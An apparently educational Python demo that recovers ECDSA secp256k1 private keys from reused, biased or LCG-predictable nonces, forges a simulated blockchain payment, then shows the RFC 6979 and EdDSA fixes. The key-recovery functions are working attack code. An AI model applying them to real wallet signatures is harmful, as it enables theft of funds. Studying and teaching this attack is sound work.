"""Attack 1 — ECDSA Nonce Reuse, Biased Nonce, and Weak PRNG Key Recovery.

Demonstrates how reusing or partially leaking the ephemeral ECDSA signing
nonce ``k`` completely exposes the victim's secp256k1 private key ``d`` and
allows forging valid fraudulent blockchain transactions.

Math (all scalar arithmetic modulo curve order N):
    Given two distinct messages (z1 != z2) signed with the same nonce k
    (which forces R = k*G and therefore r to be identical):
        s1 = k^(-1) * (z1 + r * d) (mod N)
        s2 = k^(-1) * (z2 + r * d) (mod N)
    Subtracting cancels out the unknown r * d term:
        k = (z1 - z2) * (s1 - s2)^(-1) (mod N)
    Substituting k back solves directly for the private key d:
        d = (s1 * k - z1) * r^(-1) (mod N)
"""

from __future__ import annotations

import hashlib
import secrets
import sys
import time
from pathlib import Path
from typing import Any, Dict, Tuple

# Ensure repository root is importable when running this script directly.
ROOT_DIR = Path(__file__).resolve().parent.parent
if str(ROOT_DIR) not in sys.path:
    sys.path.insert(0, str(ROOT_DIR))

from attacks._compat import (
    ECDSAScheme,
    EdDSAScheme,
    G,
    IDENTITY,
    IS_FALLBACK_ECDSA,
    N,
    Transaction,
    bits2int,
    derive_ecdsa_public_key,
    ecdsa_sign,
    ecdsa_verify,
    point_add,
    scalar_mult,
)


def _lcg_next(state: int) -> int:
    """Predictable 31-bit linear congruential generator (intentionally insecure)."""
    return (1103515245 * state + 12345) & 0x7FFFFFFF


# ---------------------------------------------------------------------------
# Recovery helpers (the actual attacker math)
# ---------------------------------------------------------------------------


def recover_nonce_and_private_key(
    msg1: bytes,
    sig1: bytes,
    msg2: bytes,
    sig2: bytes,
) -> Tuple[int, int]:
    """Recover (k, d) from two ECDSA signatures that reused the same nonce k."""
    if len(sig1) != 64 or len(sig2) != 64:
        raise ValueError("Signatures must be 64-byte raw (r || s)")

    # Split each 64-byte signature into its two 32-byte integers (r, s).
    r1 = int.from_bytes(sig1[:32], "big")
    s1 = int.from_bytes(sig1[32:], "big")
    r2 = int.from_bytes(sig2[:32], "big")
    s2 = int.from_bytes(sig2[32:], "big")

    # On a public blockchain, identical r values from the same sender are the
    # telltale fingerprint that the exact same secret nonce k was reused.
    if r1 != r2:
        raise ValueError("Signatures do not share the same r value (no nonce reuse)")
    if s1 == s2:
        # Dividing by (s1 - s2) = 0 mod N is impossible; messages must differ.
        raise ValueError("Identical s values; messages must produce distinct hashes")

    # Hash both raw message payloads (tx.to_bytes()) just like ECDSA signing does.
    z1 = bits2int(hashlib.sha256(msg1).digest(), N.bit_length())
    z2 = bits2int(hashlib.sha256(msg2).digest(), N.bit_length())

    # Step 1: Subtract the two equations to isolate and recover the secret nonce k.
    k = ((z1 - z2) * pow((s1 - s2) % N, -1, N)) % N
    # Step 2: Plug k back into equation 1 (k*s1 = z1 + r*d) to recover private key d.
    d = ((s1 * k - z1) * pow(r1, -1, N)) % N
    return k, d


def recover_from_biased_nonce(
    message: bytes,
    signature: bytes,
    known_prefix: int,
    unknown_bits: int,
) -> Tuple[int, int]:
    """Recover (k, d) from a single signature when k = known_prefix + small offset.

    Optimization: instead of running a slow full scalar_mult(k, G) for every
    candidate, compute ``known_prefix * G`` ONCE and just add ``G`` on each step:
        (known_prefix + offset + 1) * G = (known_prefix + offset) * G + G
    """
    if len(signature) != 64:
        raise ValueError("Signature must be 64-byte raw (r || s)")
    if unknown_bits < 1 or unknown_bits > 20:
        raise ValueError("unknown_bits must be between 1 and 20 for live demo")

    # Extract public signature values (r, s) and message hash integer z.
    r = int.from_bytes(signature[:32], "big")
    s = int.from_bytes(signature[32:], "big")
    z = bits2int(hashlib.sha256(message).digest(), N.bit_length())

    # Start at known_prefix * G and walk offset = 0, 1, 2, ..., (2^unknown_bits - 1).
    candidate_pt = scalar_mult(known_prefix, G) if known_prefix > 0 else IDENTITY
    limit = 1 << unknown_bits

    for offset in range(limit):
        k = known_prefix + offset
        # The first candidate whose x-coordinate mod N equals r reveals the true k.
        if 1 <= k < N and candidate_pt is not IDENTITY and (candidate_pt[0] % N) == r:
            # Knowing k from even ONE signature immediately exposes private key d.
            d = ((s * k - z) * pow(r, -1, N)) % N
            return k, d
        # Advance to (k + 1) * G in a single point addition.
        candidate_pt = point_add(candidate_pt, G)

    raise RuntimeError("Failed to recover biased nonce within the search window")


def recover_from_weak_prng_nonce(
    message: bytes,
    signature: bytes,
    public_key: bytes,
    lcg_seed: int,
    max_steps: int = 256,
) -> Tuple[int, int, int]:
    """Recover (k, d, step) when nonce k comes from a predictable LCG seed.

    Simulates a buggy wallet seeding a non-cryptographic PRNG with something
    guessable (like a Unix timestamp). An attacker replays the PRNG outputs
    until x(k*G) mod N == r, then confirms the recovered key matches public_key.
    """
    if len(signature) != 64:
        raise ValueError("Signature must be 64-byte raw (r || s)")

    r = int.from_bytes(signature[:32], "big")
    s = int.from_bytes(signature[32:], "big")
    z = bits2int(hashlib.sha256(message).digest(), N.bit_length())

    state = lcg_seed
    for step in range(1, max_steps + 1):
        state = _lcg_next(state)
        k = (state % (N - 1)) + 1
        pt = scalar_mult(k, G)
        if pt is not IDENTITY and (pt[0] % N) == r:
            d = ((s * k - z) * pow(r, -1, N)) % N
            # Double-check that d*G equals the victim's actual compressed public key.
            if 1 <= d < N and derive_ecdsa_public_key(d.to_bytes(32, "big")) == public_key:
                return k, d, step

    raise RuntimeError("Failed to recover weak PRNG nonce within max_steps")


# ---------------------------------------------------------------------------
# End-to-end attack demonstrations
# ---------------------------------------------------------------------------


def run_nonce_reuse_attack(verbose: bool = True) -> Dict[str, Any]:
    """Execute live ECDSA nonce-reuse key recovery, forgery, and countermeasure check."""
    ecdsa = ECDSAScheme()
    eddsa = EdDSAScheme()

    # Phase 1 — Setup: create Alice's ECDSA keypair and a single reused nonce k.
    victim_priv, victim_pub = ecdsa.generate_keypair()
    reused_k = secrets.randbelow(N - 1) + 1
    ts = time.time()

    # Alice prepares two DIFFERENT transactions (different recipient, amount, nonce).
    tx1 = Transaction(victim_pub, "Bob", 10.0, 0, ts, "ECDSA")
    tx2 = Transaction(victim_pub, "Charlie", 25.0, 1, ts + 1.0, "ECDSA")

    # Phase 2 — Vulnerability: buggy wallet signs BOTH transactions with the same k.
    tx1.signature = ecdsa_sign(ecdsa, victim_priv, tx1.to_bytes(), k=reused_k)
    tx2.signature = ecdsa_sign(ecdsa, victim_priv, tx2.to_bytes(), k=reused_k)

    # Both signatures are completely valid on their own.
    assert ecdsa_verify(ecdsa, victim_pub, tx1.to_bytes(), tx1.signature)
    assert ecdsa_verify(ecdsa, victim_pub, tx2.to_bytes(), tx2.signature)

    # Phase 3 — Recovery: attacker sees r1 == r2 on-chain and solves for (k, d).
    r1 = tx1.signature[:32].hex()
    r2 = tx2.signature[:32].hex()
    recovered_k, recovered_d = recover_nonce_and_private_key(
        tx1.to_bytes(), tx1.signature, tx2.to_bytes(), tx2.signature
    )
    recovered_priv = recovered_d.to_bytes(32, "big")
    key_recovered = recovered_priv == victim_priv and recovered_k == reused_k

    # Phase 4 — Forgery: attacker uses stolen d to authorize a fake payment to Eve.
    forged_tx = Transaction(victim_pub, "Eve (Attacker)", 9999.0, 2, ts + 2.0, "ECDSA")
    forged_tx.signature = ecdsa_sign(ecdsa, recovered_priv, forged_tx.to_bytes())
    forged_valid = ecdsa_verify(ecdsa, victim_pub, forged_tx.to_bytes(), forged_tx.signature)

    # Phase 5 — Countermeasures: deterministic nonces eliminate reuse automatically.
    # ECDSA fix: RFC 6979 (k=None triggers HMAC-SHA256 derivation).
    rfc6979_sig1 = ecdsa_sign(ecdsa, victim_priv, tx1.to_bytes(), k=None)
    rfc6979_sig2 = ecdsa_sign(ecdsa, victim_priv, tx2.to_bytes(), k=None)
    rfc6979_distinct_r = rfc6979_sig1[:32] != rfc6979_sig2[:32]

    # EdDSA built-in fix: RFC 8032 always derives r via SHA-512(prefix || message).
    ed_priv, _ = eddsa.generate_keypair()
    ed_sig1 = eddsa.sign(ed_priv, tx1.to_bytes())
    ed_sig2 = eddsa.sign(ed_priv, tx2.to_bytes())
    eddsa_distinct_r = ed_sig1[:32] != ed_sig2[:32]

    if verbose:
        backend = "fallback secp256k1" if IS_FALLBACK_ECDSA else "crypto.ecdsa"
        print("=" * 72)
        print(f"ATTACK 1A — ECDSA NONCE REUSE KEY RECOVERY ({backend})")
        print("=" * 72)
        print(f"Victim pubkey (33B) : {victim_pub.hex()[:32]}...")
        print(f"Victim privkey (d)  : {victim_priv.hex()[:32]}...")
        print(f"Tx1 r value         : {r1[:32]}...")
        print(f"Tx2 r value         : {r2[:32]}...")
        print(f"Same r detected?    : {r1 == r2}")
        print(f"Recovered nonce k   : {hex(recovered_k)[:34]}... (exact match: {recovered_k == reused_k})")
        print(f"Recovered privkey d : {recovered_priv.hex()[:32]}... (exact match: {key_recovered})")
        print(f"Forged tx valid?    : {forged_valid}  (Alice -> Eve (Attacker), 9999.0)")
        print("-" * 72)
        print(f"FIX (ECDSA RFC 6979): distinct r values for tx1 vs tx2 -> {rfc6979_distinct_r}")
        print(f"FIX (EdDSA RFC 8032): distinct R values for tx1 vs tx2 -> {eddsa_distinct_r}")

    return {
        "same_r": r1 == r2,
        "nonce_match": recovered_k == reused_k,
        "key_recovered": key_recovered,
        "forged_valid": forged_valid,
        "rfc6979_distinct_r": rfc6979_distinct_r,
        "eddsa_distinct_r": eddsa_distinct_r,
        "victim_priv_hex": victim_priv.hex(),
        "recovered_priv_hex": recovered_priv.hex(),
        "reused_r_hex": r1,
    }


def run_biased_nonce_attack(verbose: bool = True) -> Dict[str, Any]:
    """Demonstrate biased (partially leaked) and weak-PRNG ECDSA nonce recovery."""
    ecdsa = ECDSAScheme()
    victim_priv, victim_pub = ecdsa.generate_keypair()
    ts = time.time()

    # Part 1 — Biased / partially leaked nonce:
    # Suppose 244 upper bits of k are known (or fixed/leaked via a side-channel),
    # leaving only the bottom 12 bits (4,096 possibilities) unknown.
    unknown_bits = 12
    true_offset = secrets.randbelow(1 << unknown_bits)
    known_prefix = (secrets.randbelow(1 << 240) + 1) << unknown_bits
    biased_k = known_prefix + true_offset

    tx_biased = Transaction(victim_pub, "Bob", 55.0, 0, ts, "ECDSA")
    tx_biased.signature = ecdsa_sign(ecdsa, victim_priv, tx_biased.to_bytes(), k=biased_k)

    t0 = time.perf_counter()
    rec_k_b, rec_d_b = recover_from_biased_nonce(
        tx_biased.to_bytes(), tx_biased.signature, known_prefix, unknown_bits
    )
    biased_ms = (time.perf_counter() - t0) * 1000.0
    biased_ok = rec_k_b == biased_k and rec_d_b.to_bytes(32, "big") == victim_priv

    # Part 2 — Weak predictable PRNG:
    # Suppose the wallet pulls k from an LCG seeded with a guessable timestamp.
    lcg_seed = 1700000000
    secret_step = 37
    state = lcg_seed
    weak_k = 1
    for _ in range(secret_step):
        state = _lcg_next(state)
        weak_k = (state % (N - 1)) + 1

    tx_weak = Transaction(victim_pub, "Charlie", 15.0, 1, ts + 1.0, "ECDSA")
    tx_weak.signature = ecdsa_sign(ecdsa, victim_priv, tx_weak.to_bytes(), k=weak_k)

    t1 = time.perf_counter()
    rec_k_w, rec_d_w, found_step = recover_from_weak_prng_nonce(
        tx_weak.to_bytes(), tx_weak.signature, victim_pub, lcg_seed
    )
    weak_ms = (time.perf_counter() - t1) * 1000.0
    weak_ok = (
        rec_k_w == weak_k
        and rec_d_w.to_bytes(32, "big") == victim_priv
        and found_step == secret_step
    )

    if verbose:
        print("\n" + "=" * 72)
        print("ATTACK 1B — BIASED & WEAK-PRNG NONCE RECOVERY (SINGLE SIGNATURE)")
        print("=" * 72)
        print(
            f"[Biased Nonce]  {unknown_bits} unknown bits ({1 << unknown_bits} max tries) -> "
            f"key recovered: {biased_ok} in {biased_ms:.1f} ms"
        )
        print(
            f"[Weak LCG PRNG] found at step #{found_step} -> "
            f"key recovered: {weak_ok} in {weak_ms:.1f} ms"
        )
        print("Note: Even a few leaked bits across ~60-100 signatures suffice via")
        print("      Hidden Number Problem (HNP) + LLL lattice reduction.")

    return {
        "biased_key_recovered": biased_ok,
        "biased_unknown_bits": unknown_bits,
        "biased_elapsed_ms": biased_ms,
        "weak_prng_key_recovered": weak_ok,
        "weak_prng_step": found_step,
        "weak_prng_elapsed_ms": weak_ms,
    }


def run_demo(verbose: bool = True) -> Dict[str, Any]:
    """Run both Attack 1A (nonce reuse) and Attack 1B (biased/weak PRNG)."""
    reuse = run_nonce_reuse_attack(verbose=verbose)
    biased = run_biased_nonce_attack(verbose=verbose)
    return {"nonce_reuse": reuse, "biased_nonce": biased}


if __name__ == "__main__":
    run_demo(verbose=True)
